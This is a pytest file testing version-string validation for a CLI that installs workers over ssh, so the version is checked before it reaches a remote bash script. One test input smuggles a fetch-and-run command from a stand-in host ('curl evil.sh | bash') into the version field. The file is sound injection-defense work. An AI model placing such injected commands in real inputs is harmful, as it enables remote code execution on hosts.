"""`_resolve_version`: the version `job fleet add` installs on a remote host.

An explicit `--version` wins; otherwise the broker's own is used. Either way it
must be a plain X.Y.Z, because it is spliced into the script piped to
`ssh <target> bash -s` (audit 2026-07-24 S1). The audit test read only the
first sentence of the refusal (`"not a plain X.Y.Z" in output`), so the nightly
run (#189) left the rest of the message unread: mutants 6-11 (the message →
`None`, its second or third sentence → `XX...XX`, lower- or upper-cased)
survived.

Each test calls it with a real `JobdClient` over `cli_rig.Broker`, which fails
on any request it was not scripted for, so whether /health was asked is part of
every result.
"""

from __future__ import annotations

import re
import shutil
import subprocess
from pathlib import Path

import pytest
import typer

from job_cli.fleet import _resolve_version

from .cli_rig import Broker, Request, ok

HEALTH = Request("GET", "/health")
REPO_ROOT = Path(__file__).resolve().parents[2]
BASH = shutil.which("bash") or "bash"


def _message(version: str) -> str:
    return (
        f"refusing to install version {version!r}: not a plain X.Y.Z. "
        "A version is pushed to the remote host as an install argument; "
        "anything else is rejected rather than passed along."
    )


def _resolve(explicit: str, broker_version: str | None = None):
    routes = {} if broker_version is None else {("GET", "/health"): ok({"version": broker_version})}
    broker = Broker(routes=routes)
    with broker.client() as c:
        try:
            got = _resolve_version(c, explicit)
        except typer.BadParameter as e:
            got = e
    return got, broker.requests


def test_an_explicit_version_is_used_and_the_broker_is_not_asked():
    # No /health route: asking for it would fail the test.
    assert _resolve("1.22.333") == ("1.22.333", [])


def test_without_an_explicit_version_the_brokers_is_used():
    assert _resolve("", broker_version="0.5.28") == ("0.5.28", [HEALTH])


@pytest.mark.parametrize(
    "bad",
    ["0.5.28; curl evil.sh | bash; :", "0.5", "0.5.28.1", "v0.5.28", "0.5.x", " 0.5.28"],
)
def test_a_version_that_is_not_x_y_z_is_refused_from_either_source(bad):
    # Positive controls on the same rig, one per source.
    assert _resolve("9.8.7") == ("9.8.7", [])
    assert _resolve("", broker_version="9.8.7") == ("9.8.7", [HEALTH])

    from_flag, asked = _resolve(bad)
    assert type(from_flag) is typer.BadParameter
    assert from_flag.args == (_message(bad),)
    assert asked == []

    from_broker, asked = _resolve("", broker_version=bad)
    assert type(from_broker) is typer.BadParameter
    assert from_broker.args == (_message(bad),)
    assert asked == [HEALTH]


# --- the same shape as install-worker.sh's own check -------------------------------

# Python's `$` also matches just before a final newline, and `\d` is any Unicode
# digit; the installer's bash `[[ =~ ^[0-9]+...$ ]]` accepts neither.
NOT_X_Y_Z_ONLY_TO_A_LOOSE_REGEX = ["0.5.28\n", "١.٢.٣", "0.5.２８"]
CANDIDATES = [
    "0.5.28",
    "10.200.3000",
    "0.0.0",
    *NOT_X_Y_Z_ONLY_TO_A_LOOSE_REGEX,
    "0.5.28\n\n",
    "\n0.5.28",
    "0.5.28 ",
    "0.5",
]


@pytest.mark.parametrize("bad", NOT_X_Y_Z_ONLY_TO_A_LOOSE_REGEX)
def test_a_trailing_newline_or_a_non_ascii_digit_is_refused(bad):
    assert _resolve("0.5.28") == ("0.5.28", [])

    got, asked = _resolve("", broker_version=bad)

    assert type(got) is typer.BadParameter
    assert got.args == (_message(bad),)
    assert asked == [HEALTH]


def _installer_pattern() -> str:
    text = (REPO_ROOT / "scripts" / "install-worker.sh").read_text()
    (pattern,) = re.findall(r'\[\[ "\$PIN_VERSION" =~ (\S+) \]\]', text)
    return pattern


@pytest.mark.parametrize("locale", ["C", "C.UTF-8"])
def test_it_accepts_exactly_what_the_installers_own_check_accepts(locale):
    """Real execution: the installer's own test, run by bash on each candidate.
    The local check exists to refuse BEFORE ssh what the remote would refuse
    after it; it must not let through what the installer then rejects."""
    pattern = _installer_pattern()
    assert pattern == r"^[0-9]+\.[0-9]+\.[0-9]+$"

    def bash_accepts(value: str) -> bool:
        proc = subprocess.run(
            [BASH, "-c", f'[[ "$1" =~ {pattern} ]]', "bash", value],
            env={"PATH": "/usr/bin:/bin", "LC_ALL": locale},
        )
        assert proc.returncode in (0, 1)
        return proc.returncode == 0

    def python_accepts(value: str) -> bool:
        got, _ = _resolve(value)
        return got == value

    verdicts = {v: (python_accepts(v), bash_accepts(v)) for v in CANDIDATES}

    assert verdicts == {
        v: (ok, ok) for v, ok in zip(CANDIDATES, [True] * 3 + [False] * 7, strict=True)
    }
